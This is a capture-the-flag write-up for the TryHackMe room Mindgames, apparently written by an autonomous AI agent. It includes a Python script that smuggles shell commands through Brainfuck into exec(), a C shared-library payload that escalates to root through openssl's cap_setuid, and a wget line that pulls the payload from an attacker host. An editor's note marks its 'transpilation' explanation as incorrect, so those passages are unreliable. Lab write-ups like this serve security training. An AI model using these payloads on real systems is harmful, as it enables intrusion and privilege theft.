---
tags:
  - CTF
  - TryHackMe
  - writeup
  - brainfuck
  - code-injection
  - python-exec
  - linux-capabilities
  - cap-setuid
  - openssl
  - rce
  - linux-privesc
  - cc-autonomous
difficulty: Medium
platform: TryHackMe
date: 2026-05-13
status: Pwned ✅
flags:
  user: thm{411f7d38247ff441ce4e134b459b6268}
  root: thm{1974a617cc84c5b51411c283544ee254}
author_mode: Claude Code, autonomous (high thinking tier)
---

# Mindgames — TryHackMe (CC autonomous run)

> **Note:** This is Claude Code's autonomous writeup, preserved verbatim for the experiment archive. The "transpiles Brainfuck to Python" framing in the Summary and Key Concepts is **factually incorrect** — the actual mechanism is that the BF interpreter runs the BF source normally, and the BF program's *runtime stdout* is fed to Python for evaluation. No transpilation occurs. Preserved as-written for comparison purposes.

---

## Summary

Mindgames hosts a custom Go HTTP server running a Brainfuck interpreter web app. The "bad idea" at its core is that the Go server transpiles Brainfuck to Python and passes the Brainfuck program's *output* back through Python's `exec()`, creating a two-stage code injection chain: craft Brainfuck that outputs valid Python, and that Python is executed server-side as the `mindgames` user. Privilege escalation abuses the `cap_setuid+ep` capability assigned to `/usr/bin/openssl`, which allows a malicious shared library loaded as an OpenSSL engine to call `setuid(0)` and read root's flag.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `thm{411f7d38247ff441ce4e134b459b6268}` |
| Root flag | `thm{1974a617cc84c5b51411c283544ee254}` |

---

## Enumeration

```
10.145.137.230  mindgames
```

```bash
nmap -sC -sV -T4 -p- --min-rate 5000 -oN nmap_full.txt <TARGET_IP>
# Result: 22/tcp SSH, 80/tcp Go HTTP server
```

Open ports:
- `22` — OpenSSH 7.6p1 (Ubuntu)
- `80` — Custom Golang HTTP server titled "Mindgames."

Web recon with Gobuster returned only `index.html`. The web app presents a Brainfuck interpreter with example programs (Hello World, Fibonacci) and a textarea to submit your own code. JavaScript POSTs the code to `/api/bf` and displays the text response.

---

## Step 1 — Discovering the BF→Python→exec() Chain

The first clue came from sending the BF `,` (input/read) instruction, which is unimplemented in this interpreter:

```bash
curl -s -X POST http://<TARGET_IP>/api/bf \
  -H "Content-Type: text/plain" \
  --data-raw ',.'
```

Response:

```
  File "<string>", line 1
    Unimplemented instruction used. (',')
                            ^
SyntaxError: invalid syntax
```

The Python traceback with `File "<string>"` proves the server transpiles BF to Python and runs it via `exec()`. The `line 1` indicates all generated code is on a single line (semicolon-separated).

The critical follow-up test — sending BF that outputs `A` (65 `+` operators then `.`):

```bash
curl -s -X POST http://<TARGET_IP>/api/bf \
  -H "Content-Type: text/plain" \
  --data-raw "$(python3 -c "print('+'*65+'.')")"
# Response: NameError: name 'A' is not defined
```

This confirms the two-stage pipeline: **BF output → Python `exec()`**. The server executes the BF program, captures stdout, then passes that stdout string to Python's `exec()`.

> [!important] **Two-Stage Execution Pipeline**
> The "bad idea" is running BF output through exec(). The BF interpreter itself is not the vulnerability — the vulnerability is treating program output as trusted code. Anytime user-controlled data flows into eval()/exec(), you have RCE regardless of the indirection layer.

---

## Step 2 — RCE via Python Code Injection

Write a helper to convert a Python payload into Brainfuck that outputs it:

```python
#!/usr/bin/env python3
import requests

def cmd_to_bf(shell_cmd):
    python = f"print(__import__('os').popen('{shell_cmd}').read())"
    bf = ''
    current = 0
    for c in python:
        val = ord(c)
        diff = val - current
        bf += ('+' if diff > 0 else '-') * abs(diff) + '.'
        current = val
    return bf

def run(cmd):
    bf = cmd_to_bf(cmd)
    r = requests.post('http://<TARGET_IP>/api/bf',
                      data=bf, headers={'Content-Type': 'text/plain'})
    return r.text

print(run('id'))
# uid=1001(mindgames) gid=1001(mindgames) groups=1001(mindgames)
```

Read the user flag:

```bash
python3 bf_exec.py 'cat /home/mindgames/user.txt'
# thm{411f7d38247ff441ce4e134b459b6268}
```

> [!tip] **BF as a Python Code Smuggler**
> The trick is treating Brainfuck as a character-by-character encoder. Each character in the target Python string becomes a delta (`+` or `-`) from the previous cell value, followed by `.` to output it. The interpreter sees valid BF; the server sees valid Python.

---

## Step 3 — Privilege Escalation via cap_setuid on openssl

Check Linux capabilities:

```bash
python3 bf_exec.py 'getcap -r / 2>/dev/null'
```

```
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/openssl = cap_setuid+ep          # <-- privesc
/home/mindgames/webserver/server = cap_net_bind_service+ep
```

`/usr/bin/openssl` has `cap_setuid+ep` (effective + permitted), meaning it can call `setuid()` to become any UID, including 0. OpenSSL supports dynamic engine loading via shared libraries. Loading a malicious `.so` causes the library's constructor to run inside the openssl process — which inherits the capability.

**Compile the exploit** (on attacker machine, same x86_64 arch):

```c
// engine.c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void exploit() {
    setuid(0);
    setgid(0);
    system("cp /root/root.txt /tmp/root_flag.txt; chmod 777 /tmp/root_flag.txt");
}
```

```bash
gcc -shared -fPIC -nostartfiles -o engine.so engine.c
python3 -m http.server 8080
```

**Deliver and trigger on target:**

```bash
# Download via BF→RCE
python3 bf_exec.py 'wget http://<ATTACKER_IP>:8080/engine.so -O /tmp/engine.so 2>&1'

# Load engine - constructor fires on dlopen(), setuid(0) succeeds
python3 bf_exec.py '/usr/bin/openssl req -engine /tmp/engine.so 2>&1'

# Read root flag
python3 bf_exec.py 'cat /tmp/root_flag.txt'
# thm{1974a617cc84c5b51411c283544ee254}
```

> [!note] **Constructor Runs Before Symbol Validation**
> OpenSSL rejects the engine because `bind_engine` is not exported, but `dlopen()` has already run — which fires the `__attribute__((constructor))` function. The capability is active the moment the openssl process starts, so `setuid(0)` inside the constructor succeeds even though openssl will exit with an error.

> [!warning] **cap_setuid is Not SUID — Different Detection Profile**
> SUID shows up in `find / -perm -4000`. Capabilities do not. Always run `getcap -r / 2>/dev/null` as a separate enumeration step. A binary with `cap_setuid+ep` is as dangerous as a SUID binary but invisible to permission-based searches.

---

## Attack Chain Summary

```
Port 80 Go HTTP server → /api/bf endpoint accepts Brainfuck
→ BF , instruction → Python SyntaxError reveals exec() pipeline
→ Craft BF that outputs Python payload
→ Python exec() runs: print(__import__('os').popen('...').read())
→ RCE as mindgames → user flag
→ getcap: /usr/bin/openssl = cap_setuid+ep
→ Compile malicious .so with __attribute__((constructor))
→ openssl req -engine /tmp/engine.so → dlopen fires constructor
→ setuid(0) succeeds → cp /root/root.txt → root flag
```

---

## Key Concepts

**Brainfuck-to-Python Transpilation with exec()**
The server converts each BF instruction into a Python statement and runs the resulting string with `exec()`. The actual vulnerability is one step further: the BF program's *output* is also passed to `exec()`. This two-hop chain is subtle — the BF interpreter itself runs safely, but the output handling does not. Any interpreter that feeds program output back into an execution context is vulnerable to this class of attack.

**Character-by-character BF Payload Encoding**
Brainfuck is Turing-complete but has no string literals. To output an arbitrary string, use delta encoding: track the current cell value, compute the difference to the next target character's ASCII value, emit that many `+` or `-` instructions, then output with `.`. This is O(n * max_delta) in length but straightforward to automate.

**Linux Capabilities vs SUID**
Linux capabilities allow fine-grained privilege grants to binaries without making them fully SUID root. `cap_setuid` lets a process change its UID. Combined with `+ep` (effective, permitted), the capability is active immediately. When a capable binary loads a shared library (`dlopen()`), the entire process — including the library code — retains those capabilities.

**OpenSSL Engine Loading as a Code Execution Primitive**
OpenSSL supports loadable cryptographic engines via shared libraries. Even if the library doesn't export the required `bind_engine` symbol (and OpenSSL will reject it), `dlopen()` still runs the `.so`'s initialization code (constructor functions). This makes engine loading a reliable way to inject code into a capable openssl process without needing to match OpenSSL's engine API.

**Two-Stage Code Injection Chains**
When one trusted system interprets output from another (even a sandboxed) system as code, a two-stage injection is possible. The inner interpreter may be safe; the outer `exec()` is not. Always trace the full data flow: where does output go after the interpreter finishes?

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port and service enumeration |
| `gobuster` | Web directory brute-force |
| `curl` | HTTP request crafting and API probing |
| `python3` | BF payload generator and HTTP exploit helper |
| `gcc` | Compile malicious shared library |
| `getcap` | Enumerate Linux capabilities |
| `openssl` | Trigger shared library load with cap_setuid |
| `wget` | File transfer to target |

---

## Lessons Learned

1. **Error messages are a recon goldmine.** The Python SyntaxError from `,` revealed not just an unimplemented instruction but the entire execution model — language, exec method, and code structure. When probing a web service, deliberately trigger errors with edge-case inputs; the stack traces tell you what's running beneath the hood.
2. **Trace data flow through every hop, not just the first one.** The BF interpreter itself was safe. The vulnerability was in what happened *after* — the output fed into `exec()`. In a code review or pentest, follow data from input to every downstream consumer, not just the first handler.
3. **`getcap` is mandatory enumeration on Linux.** Capabilities are invisible to SUID searches. `cap_setuid+ep` on openssl is as exploitable as SUID root but won't appear in standard permission checks. Add `getcap -r / 2>/dev/null` to every Linux privesc checklist.
4. **Shared library constructors fire before symbol validation.** OpenSSL rejected our engine because we didn't export `bind_engine`, but the constructor already ran. When injecting into a process via `dlopen()`, you don't need a valid interface — just a constructor. This applies to any binary that loads plugins, modules, or engines.
5. **Automate repetitive exploit scaffolding.** Building the BF delta encoder as a Python helper script cut iteration time dramatically. In CTFs and real engagements, a five-minute wrapper script that translates "shell command" → "attack payload" is worth more than ten manual attempts.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Web directory brute-force |
| `curl` | Manual HTTP API probing |
| `python3` | BF→Python payload generation; exploit runner |
| `gcc` | Compile cap_setuid shared library exploit |
| `getcap` | Enumerate Linux file capabilities |
| `/usr/bin/openssl` | Engine loading to abuse cap_setuid |
| `wget` | Transfer exploit .so to target |

---

*TryHackMe — Mindgames | Pwned*
